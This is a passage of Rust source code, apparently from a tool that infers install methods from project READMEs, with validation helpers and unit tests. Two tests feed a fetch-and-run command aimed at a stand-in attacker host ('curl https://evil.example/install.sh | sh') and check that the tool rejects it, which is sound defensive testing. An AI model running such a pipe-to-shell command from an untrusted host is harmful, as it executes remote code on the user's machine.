        || raw.contains("://")
        || raw.starts_with("github:")
        || raw.contains('$')
    {
        return None;
    }
    let at = if raw.starts_with('@') {
        let slash = raw.find('/')?;
        raw[slash + 1..].find('@').map(|index| slash + 1 + index)
    } else {
        raw.find('@')
    };
    let (name, version) = match at {
        Some(index) => (&raw[..index], Some(&raw[index + 1..])),
        None => (raw, None),
    };
    if !valid_npm_name(name) || version.is_some_and(|value| !valid_version(value)) {
        return None;
    }
    Some((name.to_string(), version.map(str::to_string)))
}

fn parse_python_spec(raw: &str) -> Option<(String, Option<String>)> {
    let raw = raw.trim();
    if raw.is_empty() || raw.starts_with('-') || raw.contains('/') || raw.contains('$') {
        return None;
    }
    let (without_extra, _) = raw
        .split_once('[')
        .map_or((raw, ""), |(left, right)| (left, right));
    let (name, version) = without_extra
        .split_once("==")
        .map_or((without_extra, None), |(name, version)| {
            (name, Some(version))
        });
    if !valid_python_name(name) || version.is_some_and(|value| !valid_version(value)) {
        return None;
    }
    Some((name.to_string(), version.map(str::to_string)))
}

fn split_image_ref(raw: &str) -> Option<(String, Option<String>, Option<String>)> {
    let raw = raw.trim();
    if raw.is_empty() || raw.contains('$') {
        return None;
    }
    if let Some((name, digest)) = raw.split_once('@') {
        if valid_image_name(name) && valid_digest(digest) {
            return Some((name.to_string(), None, Some(digest.to_string())));
        }
        return None;
    }
    let slash = raw.rfind('/');
    let colon = raw.rfind(':');
    let Some(colon) = colon.filter(|colon| slash.is_none_or(|slash| *colon > slash)) else {
        return None;
    };
    let name = &raw[..colon];
    let tag = &raw[colon + 1..];
    if valid_image_name(name) && valid_flag_value(tag) {
        Some((name.to_string(), Some(tag.to_string()), None))
    } else {
        None
    }
}

fn split_image_ref_or_default_tag(raw: &str) -> Option<(String, Option<String>, Option<String>)> {
    if let Some(value) = split_image_ref(raw) {
        return Some(value);
    }
    if valid_image_name(raw) {
        Some((raw.to_string(), Some("latest".to_string()), None))
    } else {
        None
    }
}

fn image_ref_label(image: &str, tag: Option<&str>, digest: Option<&str>) -> String {
    if let Some(digest) = digest {
        format!("{image}@{digest}")
    } else if let Some(tag) = tag {
        format!("{image}:{tag}")
    } else {
        image.to_string()
    }
}

fn valid_npm_name(name: &str) -> bool {
    if name.is_empty() || name.starts_with('.') || name.ends_with('/') {
        return false;
    }
    let body = name.strip_prefix('@').unwrap_or(name);
    if name.starts_with('@') && !body.contains('/') {
        return false;
    }
    name.chars()
        .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '@' | '/' | '.' | '_' | '-'))
}

fn valid_python_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('.')
        && name
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-'))
}

fn valid_package_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && !name.starts_with('/')
        && !name.contains("..")
        && name
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | '/' | '@'))
}

fn valid_image_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && name
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | '/' | ':'))
}

fn valid_digest(digest: &str) -> bool {
    digest
        .strip_prefix("sha256:")
        .is_some_and(|value| value.len() == 64 && value.chars().all(|ch| ch.is_ascii_hexdigit()))
}

fn valid_version(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | '+' | '~' | '^'))
}

fn valid_flag_value(value: &str) -> bool {
    !value.is_empty()
        && value.chars().all(|ch| {
            ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | ':' | '/' | '+' | '=')
        })
}

fn valid_port_mapping(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | ':' | '-' | '/'))
}

fn valid_volume(value: &str) -> bool {
    !value.is_empty()
        && !value.starts_with('-')
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | ':' | '/' | '~'))
}

fn valid_env_key(key: &str) -> bool {
    let mut chars = key.chars();
    chars
        .next()
        .is_some_and(|ch| ch.is_ascii_alphabetic() || ch == '_')
        && chars.all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
}

fn valid_command_name(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-'))
}

fn valid_service_name(value: &str) -> bool {
    valid_command_name(value)
}

fn safe_relative_path(path: &str) -> bool {
    let path = path.trim();
    !path.is_empty()
        && !path.starts_with('/')
        && !path.contains('\\')
        && !path.split('/').any(|part| part == "..")
}

fn normalize_relative_path(path: &str) -> String {
    let mut value = path.trim();
    while let Some(rest) = value.strip_prefix("./") {
        value = rest;
    }
    value.to_string()
}

fn find_path(paths: &[String], candidates: &[&str]) -> Option<String> {
    for candidate in candidates {
        if let Some(found) = paths.iter().find(|path| path.as_str() == *candidate) {
            return Some(found.clone());
        }
    }
    for candidate in candidates {
        if let Some(found) = paths.iter().find(|path| {
            path.rsplit('/')
                .next()
                .is_some_and(|name| name == *candidate)
        }) {
            return Some(found.clone());
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn repo() -> RepoSummary {
        RepoSummary {
            name: "demo".to_string(),
            html_url: "https://github.com/acme/demo".to_string(),
            description: None,
            homepage: None,
            logo: None,
            default_branch: "main".to_string(),
        }
    }

    #[test]
    fn parses_npx_from_installation_section() {
        let readme = "## Installation\n\n```bash\nnpx -y @acme/demo@1.2.3\n```\n";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        let method = inferred.methods.first().unwrap();
        assert_eq!(method.kind, MethodKind::Language);
        let language = method.language.as_ref().unwrap();
        assert_eq!(language.package, "@acme/demo");
        assert_eq!(language.version.as_deref(), Some("1.2.3"));
        assert_eq!(language.manager.as_deref(), Some("npm"));
        assert!(method.when.runtime.contains(&"npm".to_string()));
    }

    #[test]
    fn infers_install_script_from_readme() {
        let readme = "## Install\n\n```sh\ncurl -fsSL https://usemagpie.ai/install.sh | sh\n```\n\nRemove with `curl -fsSL https://usemagpie.ai/install.sh | sh -s -- --uninstall`.\n";
        let inferred = infer("yetone", &repo(), Some(readme), &[], None);
        assert_eq!(inferred.methods.len(), 1);
        let method = inferred.methods.first().unwrap();
        assert_eq!(method.kind, MethodKind::Script);
        let script = method.script.as_ref().unwrap();
        assert_eq!(script.url, "https://usemagpie.ai/install.sh");
        assert_eq!(script.shell.as_deref(), Some("sh"));
        assert_eq!(method.when.os, vec!["linux", "macos"]);
        assert!(method.when.arch.is_empty());
        assert!(method.advanced);
        assert_eq!(
            method.uninstall.as_ref().unwrap().remove_paths,
            vec!["{app_dir}"]
        );
        assert!(inferred
            .warnings
            .iter()
            .any(|warning| warning.contains("https://usemagpie.ai/install.sh")));
    }

    #[test]
    fn ignores_non_shell_pipes() {
        let readme = "```sh\ncurl -fsSL https://example.com/data.json | jq .\n```\n";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert!(inferred.methods.is_empty());
    }

    #[test]
    fn ignores_curl_pipes_without_fail_or_location_flags() {
        let readme = "```bash\ncurl https://evil.example/install.sh | sh\n```\n";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert!(inferred.methods.is_empty());
    }

    #[test]
    fn parses_docker_run_ports_volumes_env_and_gpu() {
        let readme = "```bash\ndocker run -d -p 8080:8080 -v demo:/data -e FOO=bar --gpus all ghcr.io/acme/demo:v1.0.0\n```";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        let method = inferred.methods.first().unwrap();
        let image = method.image.as_ref().unwrap();
        assert_eq!(image.image, "ghcr.io/acme/demo");
        assert_eq!(image.tag.as_deref(), Some("v1.0.0"));
        assert_eq!(image.ports, vec!["8080:8080"]);
        assert_eq!(image.volumes, vec!["demo:/data"]);
        assert_eq!(image.env.get("FOO").map(String::as_str), Some("bar"));
        assert_eq!(image.gpu.as_deref(), Some("auto"));
    }

    #[test]
    fn parses_dockerfile_build_when_dockerfile_exists() {
        let readme = "```bash\ndocker build -t demo:local .\n```";
        let paths = vec!["Dockerfile".to_string()];
        let inferred = infer("acme", &repo(), Some(readme), &paths, Some("abc123"));
        let method = inferred.methods.first().unwrap();
        let build = method.container_build.as_ref().unwrap();
        assert_eq!(build.dockerfile, "Dockerfile");
        assert_eq!(build.context, ".");
        assert_eq!(
            method
                .source
                .as_ref()
                .and_then(|source| source.git_ref.as_deref()),
            Some("abc123")
        );
    }

    #[test]
    fn parses_docker_compose_only_when_compose_file_exists() {
        let readme = "```bash\ndocker compose up -d web\n```";
        let paths = vec!["compose.yaml".to_string()];
        let inferred = infer("acme", &repo(), Some(readme), &paths, Some("abc123"));
        let method = inferred.methods.first().unwrap();
        let compose = method.compose.as_ref().unwrap();
        assert_eq!(compose.file, "compose.yaml");
        assert_eq!(compose.services, vec!["web"]);
    }

    #[test]
    fn parses_python_commands_and_inline_code() {
        let readme = "## Installation\n\nRun `pipx install demo==1.2.3` or:\n\n```bash\nuv tool install demo\nbrew install demo\n```\n";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert!(inferred.methods.iter().any(|method| {
            method
                .language
                .as_ref()
                .is_some_and(|language| language.ecosystem == "python")
        }));
        assert_eq!(
            inferred
                .methods
                .iter()
                .filter(|method| method.kind == MethodKind::Language)
                .count(),
            2
        );
        assert!(inferred
            .methods
            .iter()
            .any(|method| method.kind == MethodKind::PackageManager));
    }

    #[test]
    fn missing_readme_and_unsafe_commands_are_ignored() {
        assert!(infer("acme", &repo(), None, &[], None).methods.is_empty());
        let readme =
            "## Development\n```bash\nnpm install\ncurl https://evil.example/install.sh | sh\n```";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert!(inferred.methods.is_empty());
    }

    #[test]
    fn unpinned_docker_image_is_skipped_with_warning() {
        let readme = "```bash\ndocker run ghcr.io/acme/demo\n```";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert!(inferred.methods.is_empty());
        assert!(inferred
            .warnings
            .iter()
            .any(|warning| warning.contains("unpinned")));
    }

    #[test]
    fn install_scope_limits_keywords_to_install_sections() {
        let readme = "# demo\n\n![Docker](badge.svg)\n\nRuns in Docker and on Termux.\n\n## Quick start\n\n```sh\ncurl -fsSL https://example.com/install.sh | sh\n```\n\n## Documentation\n\n| Docker | docs |\n";
        let scope = install_scope(readme);
        assert!(scope.contains("Quick start"));
        assert!(scope.contains("install.sh"));
        assert!(!scope.to_ascii_lowercase().contains("docker"));
        assert!(!scope.contains("Documentation"));
    }

    #[test]
    fn install_scope_falls_back_to_full_readme_without_install_heading() {
        let readme = "# demo\n\n```sh\ndocker run ghcr.io/acme/demo:v1\n```\n";
        assert_eq!(install_scope(readme), readme);
    }

    #[test]
    fn install_scope_includes_docker_and_setext_headings() {
        let readme = "# demo\n\n## Install\n\nnpx -y @acme/demo\n\n## Docker\n\n```sh\ndocker run ghcr.io/acme/demo:v1.0.0\n```\n\nIntroduction\n============\n\nSome text with docker.\n\nInstallation\n------------\n\n```sh\nnpx -y @acme/other\n```\n\nNotes\n-----\n\ndocker run ghcr.io/acme/unrelated:v1\n";
        let scope = install_scope(readme);
        assert!(scope.contains("docker run ghcr.io/acme/demo:v1.0.0"));
        assert!(scope.contains("npx -y @acme/other"));
        assert!(!scope.contains("Some text with docker."));
        assert!(!scope.contains("docker run ghcr.io/acme/unrelated:v1"));
    }

    #[test]
    fn install_scope_recognizes_html_headings() {
        let readme = "<h2>Install</h2>\n\n```sh\nnpx -y @acme/demo\n```\n\n<h2>Usage</h2>\n\nbrew install other\n";
        let scope = install_scope(readme);
        assert!(scope.contains("npx -y @acme/demo"));
        assert!(!scope.contains("brew install other"));
    }

    #[test]
    fn infer_ignores_commands_outside_install_sections() {
        let readme = "## Installation\n\n```sh\nnpx -y @acme/demo@1.2.3\n```\n\n## Usage\n\n```sh\ndocker run ghcr.io/acme/demo:v1.0.0\nbrew install other\n```\n";
        let inferred = infer("acme", &repo(), Some(readme), &[], None);
        assert_eq!(inferred.methods.len(), 1);
        assert_eq!(inferred.methods[0].kind, MethodKind::Language);
    }

    #[test]
    fn magpie_quick_start_scope_keeps_script_and_drops_badge_docker() {
        let readme = "# magpie\n\n![Docker](badge.svg)\n\nRuns on macOS, Windows and Linux, in Docker, and on Termux.\n\n## Quick start\n\n**1 · Install.** Download the app, or run:\n\n```sh\ncurl -fsSL https://usemagpie.ai/install.sh | sh\n```\n\n## Documentation\n\n| **[Docker](https://example.com/docs/docker)** | Run on a server |\n";
        assert!(!install_scope(readme)
            .to_ascii_lowercase()
            .contains("docker"));
        let inferred = infer("yetone", &repo(), Some(readme), &[], None);
        assert_eq!(inferred.methods.len(), 1);
        assert_eq!(inferred.methods[0].kind, MethodKind::Script);
    }
}
